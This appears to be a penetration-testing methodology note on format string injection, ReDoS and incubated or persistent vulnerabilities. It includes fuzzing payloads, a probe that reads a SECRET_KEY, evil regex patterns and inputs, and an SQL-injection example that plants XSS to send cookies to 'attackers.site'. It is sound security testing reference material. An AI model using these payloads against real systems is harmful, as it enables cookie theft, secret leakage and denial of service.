# Format String, ReDoS & Incubated/Persistent

## Format String Injection (WSTG-INPV-13)

User input reaches a format-string function (`printf`-family) directly; conversion specifiers read (and in C/C++/Perl with `%n`, write) process memory.

```c
printf(userName);   // vulnerable — should be printf("%s", userName)
```
`%p%p%p%p%p` dumps memory contents (info leak); `%n` writes to memory
(C/C++/Perl only — memory corruption/potential RCE). Languages without
`%n` (Java `String.format`, PHP `printf`) can still leak unintended data
or crash with an unhandled-exception DoS on a malformed specifier.

```bash
# manual probe (URL-encode % and { since they're special in a URL)
?username=%25s%25s%25s%25n
# fuzz file for wfuzz
alice
%s%s%s%n
%p%p%p%p%p
{event.__init__.__globals__[CONFIG][SECRET_KEY]}
wfuzz -c -z file,fuzz.txt,urlencode https://target/userinfo?username=FUZZ
```
A `500`/timeout/crash response on the specifier payloads (vs `200` on the benign `alice` baseline) confirms the vulnerability. Static tools: Flawfinder (C/C++), FindSecurityBugs `FORMAT_STRING_MANIPULATION` (Java), phpsa (PHP).

## Regular Expression Denial of Service (ReDoS)

User input reaches a regex with catastrophic backtracking: a crafted string makes matching take exponential (or high-polynomial) time, pinning a worker for seconds to hours.

**Evil regex patterns** — nested or overlapping quantifiers where the engine can partition the same substring multiple ways before failing to match:
```
(a+)+
(a|a)+
(a|aa)+
([a-zA-Z]+)*
(a*)*
```
Common homes: loosely-written validators (email addresses, URLs, "any of these repeated" patterns), hand-rolled balanced-delimiter patterns, copy-pasted regexes.

**Confirming a candidate pattern** — construct an input that matches the vulnerable sub-pattern many times over, then fails the overall match at the last character:
```
"a" * 30 + "!"     # against (a+)+$ or similar — each extra "a" roughly doubles matching time
```
Increase the repeat count incrementally and time the response — a sharp exponential/polynomial knee after near-linear growth confirms catastrophic backtracking.

**Backtrack-limit testing** — engines with a backtrack cap (PHP's PCRE, .NET with a configured timeout) still show an observable behavior change (error, truncated/empty match, consistent timeout at a fixed input size); document as a partial finding rather than dismissing once a hard limit is hit.

**Severity** (`skill_ref('web-methodology', 'severity')`): a single request that pins one worker for seconds is
**medium**, or **high** where there is no rate limit and repeated requests sustain the stall; **critical** only
when worker-pool exhaustion denying the application to other users is demonstrated. A hard backtrack limit that
only returns an error at a large input is **low to medium**; say what was shown. Prove exhaustion with a small burst
of 5–10 concurrent requests; never scale up without operator approval, and record the request rate and response
times as the evidence.

Grep targets by language for regex compiled without a backtracking
limit or timeout: Python `re.compile`/`re.match` (no built-in timeout —
the third-party `regex` module or a wrapped `signal.alarm`/thread-based
timeout is the only mitigation), JavaScript `RegExp`/
`String.prototype.match` (Node.js has no built-in timeout either), Java
`Pattern.compile` (vulnerable unless paired with an external timeout
wrapper), Ruby `Regexp.new`. .NET's
`System.Text.RegularExpressions.Regex` is the notable exception with an
optional constructor-level `matchTimeout`.

## Incubated / Persistent Vulnerabilities (WSTG-INPV-14)

Combine a storage vulnerability (weak input validation where data is persisted) with a delivery vulnerability (weak output validation where it is replayed) to hit many victims at once. Combinations: malicious file upload triggering a client-side parser bug on view; stored XSS in a forum; **SQL injection used purely to plant an XSS payload** in a field the app later renders unsanitized (e.g. a site-wide footer); a misconfigured admin console (unauthenticated Tomcat Manager) used to deploy a malicious WAR as a persistent foothold.
```sql
SELECT field1, field2, field3 FROM table_x WHERE field2 = 'x';
   UPDATE footer SET notice = 'Copyright 1999-2030
     <script>document.write(\'<img src="https://attackers.site/cv.jpg?\'+document.cookie+\'">\')</script>'
   WHERE notice = 'Copyright 1999-2030';
```
Testing approach: once a storage-side vuln is confirmed, separately verify weak *output* validation at every plausible recall point, then set up a listener and trigger/wait for the recall step.
